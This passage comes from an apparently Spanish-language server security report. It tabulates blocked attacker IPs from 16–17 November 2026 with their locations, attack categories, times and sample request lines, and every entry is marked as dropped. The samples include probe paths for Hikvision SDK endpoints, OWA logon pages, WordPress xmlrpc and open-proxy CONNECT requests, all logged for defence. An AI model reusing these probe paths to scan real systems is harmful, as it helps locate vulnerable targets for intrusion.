| 161 | The Netherlands (Rotterdam) | `185.189.182.234` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 12:54:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 162 | Hong Kong (Sheung Wan) | `45.138.12.168` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 12:29:23` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 163 | China (Suzhou) | `157.0.72.217` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 12:19:10` | 1 | `GET /cbs/static/login.html HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 164 | United States (San Diego) | `71.6.155.70` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 11:02:29` | 1 | `GET /.well-known/pki-validation/update HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 165 | Belgium (Brussels) | `34.77.150.181` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 10:05:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 166 | United States (Santa Clara) | `142.252.248.232` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 09:11:18` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 167 | United States (Pleasanton) | `184.105.247.252` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 08:52:51` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 168 | United States (Ashburn) | `43.165.126.130` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 08:38:37` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 169 | United States (Ashburn) | `43.166.131.228` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 08:36:08` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 170 | United States (Cedar Knolls) | `198.74.56.6` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 08:28:31` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 171 | Hong Kong (Mong Kok) | `103.151.172.13` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 07:37:37` | 1 | `POST /api/v1/auth/login HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 172 | United States (Des Moines) | `20.46.254.81` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 07:28:30` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 173 | Belgium (Brussels) | `35.210.161.103` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 06:29:16` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 174 | Germany (Frankfurt am Main) | `69.5.169.205` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 05:42:02` | 1 | `\x16\x03\x01\x02\x90\x01\x00\x02\x8C\x03\x03u...` | Bloqueado (`DROP` + `444`) |
| 175 | Germany (Frankfurt am Main) | `69.5.169.128` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 05:42:02` | 1 | `\x16\x03\x01\x02\xA2\x01\x00\x02\x9E\x03\x03\...` | Bloqueado (`DROP` + `444`) |
| 176 | Germany (Frankfurt am Main) | `69.5.169.199` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:42:02` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 177 | Germany (Frankfurt am Main) | `69.5.169.223` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:42:01` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 178 | Germany (Frankfurt am Main) | `69.5.169.251` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 05:42:01` | 1 | `\x00\x0E8\xB9\x14\xA1{>\x8B\x13\xE0\x00\x00\x...` | Bloqueado (`DROP` + `444`) |
| 179 | Germany (Frankfurt am Main) | `69.5.169.203` | Fuzzing TLS / Handshake Corrupto (HTTP 400) | `2026-11-17 05:42:01` | 1 | `\x16\x03\x01\x02\x9F\x01\x00\x02\x9B\x03\x03n...` | Bloqueado (`DROP` + `444`) |
| 180 | United Kingdom (City of London) | `64.205.72.49` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:41:50` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 181 | United States (Cedar Knolls) | `172.105.128.11` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:38:08` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 182 | United States (San Antonio) | `20.65.219.194` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 05:18:31` | 1 | `GET /developmentserver/metadatauploader HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 183 | United States (Minkler) | `47.88.5.56` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 05:16:01` | 1 | `GET /static/admin/javascript/hetong.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 184 | United States (Santa Clara) | `47.251.15.21` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 05:16:00` | 1 | `GET /static/admin/javascript/hetong.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 185 | United States (Minkler) | `47.88.94.159` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 05:16:00` | 1 | `GET /static/admin/javascript/hetong.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 186 | United States (Minkler) | `47.88.94.161` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:15:59` | 1 | `GET /Public/home/js/check.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 187 | United States (Minkler) | `47.88.93.234` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:15:59` | 1 | `GET /Public/home/js/check.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 188 | United States (Minkler) | `47.88.6.178` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:15:59` | 1 | `GET /Public/home/js/check.js HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 189 | United States (Minkler) | `47.88.90.156` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:15:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 190 | United States (Santa Clara) | `47.251.14.232` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:15:58` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 191 | United States (Santa Clara) | `47.254.76.138` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 05:15:57` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 192 | China (Qingyuan) | `223.146.53.113` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 04:27:03` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 193 | China (Guancheng) | `39.149.191.159` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 04:26:59` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 194 | China (Guangzhou) | `112.35.70.142` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 04:26:49` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 195 | China (Zhengzhou) | `115.52.186.84` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 04:26:36` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 196 | Slovenia (Ljubljana) | `102.220.161.173` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-17 04:22:23` | 1 | `CONNECT 102.220.161.173:80 HTTP/1.0` | Bloqueado (`DROP` + `444`) |
| 197 | Hong Kong (Hong Kong) | `43.161.233.190` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 03:28:46` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 198 | United States (Los Angeles) | `207.174.5.57` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 03:26:43` | 1 | `GET /human.aspx HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 199 | United States (Santa Clara) | `43.153.71.132` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 03:25:25` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 200 | United States (Boydton) | `20.119.97.126` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 03:20:34` | 1 | `GET /portal/redlion HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 201 | United States (Denver) | `172.120.174.37` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 02:45:42` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 202 | United States (Washington) | `216.25.124.24` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 02:41:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 203 | United States (Hillsboro) | `5.78.212.182` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 02:30:26` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 204 | Hong Kong (Hong Kong) | `46.151.178.14` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 01:53:39` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 205 | United States (Los Angeles) | `172.236.228.224` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-17 01:00:53` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 206 | United States (San Diego) | `71.6.199.65` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-17 00:45:05` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 207 | United States (Des Moines) | `172.212.226.229` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-17 00:23:56` | 1 | `GET /owa/auth/logon.aspx HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 208 | Canada (Toronto) | `45.194.92.57` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-17 00:11:34` | 1 | `GET http://azenv.net/ HTTP/1.1` | Bloqueado (`DROP` + `444`) |

### 🛡️ Día 2026-11-16 (8 IPs atacantes registradas y bloqueadas)

| # | País | IP Atacante | Tipo de Ataque | Hora Detección (CET) | Reqs | Vector / Muestra de Payload | Estado |
| :-: | :--- | :--- | :--- | :--- | :-: | :--- | :--- |
| 1 | Poland (Warsaw) | `95.214.53.196` | Abuso de Proxy Abierto / SOCKS / WebDAV (CONNECT, PROPFIND) | `2026-11-16 23:54:22` | 24 | `GET http://httpbin.org/get HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 2 | Germany (Frankfurt am Main) | `195.182.16.23` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-16 23:07:44` | 16 | `GET /SDK/webLanguage HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 3 | Hong Kong (Quarry Bay) | `5.187.38.30` | Exploit RCE / Paneles Admin (Hikvision SDK, Cisco, OWA, PHP) | `2026-11-16 23:36:30` | 12 | `GET /SDK/webLanguage HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 4 | The Netherlands (Amsterdam) | `91.92.40.202` | Explotación CMS / WordPress (wp-login, xmlrpc) | `2026-11-16 23:51:04` | 3 | `POST /xmlrpc/2/db HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 5 | Israel (Tel Aviv) | `77.91.71.90` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-16 23:03:58` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 6 | Poland (Warsaw) | `87.251.64.132` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-16 23:03:23` | 2 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 7 | United States (San Antonio) | `40.74.212.176` | Escáner Automatizado de Vulnerabilidades (ZGrab, Censys, Bots) | `2026-11-16 23:57:11` | 1 | `POST /mcp HTTP/1.1` | Bloqueado (`DROP` + `444`) |
| 8 | Germany (Berlin) | `194.187.176.104` | Escaneo Directo a IP / Sondeo de Host (HTTP 444/400) | `2026-11-16 23:55:06` | 1 | `GET / HTTP/1.1` | Bloqueado (`DROP` + `444`) |
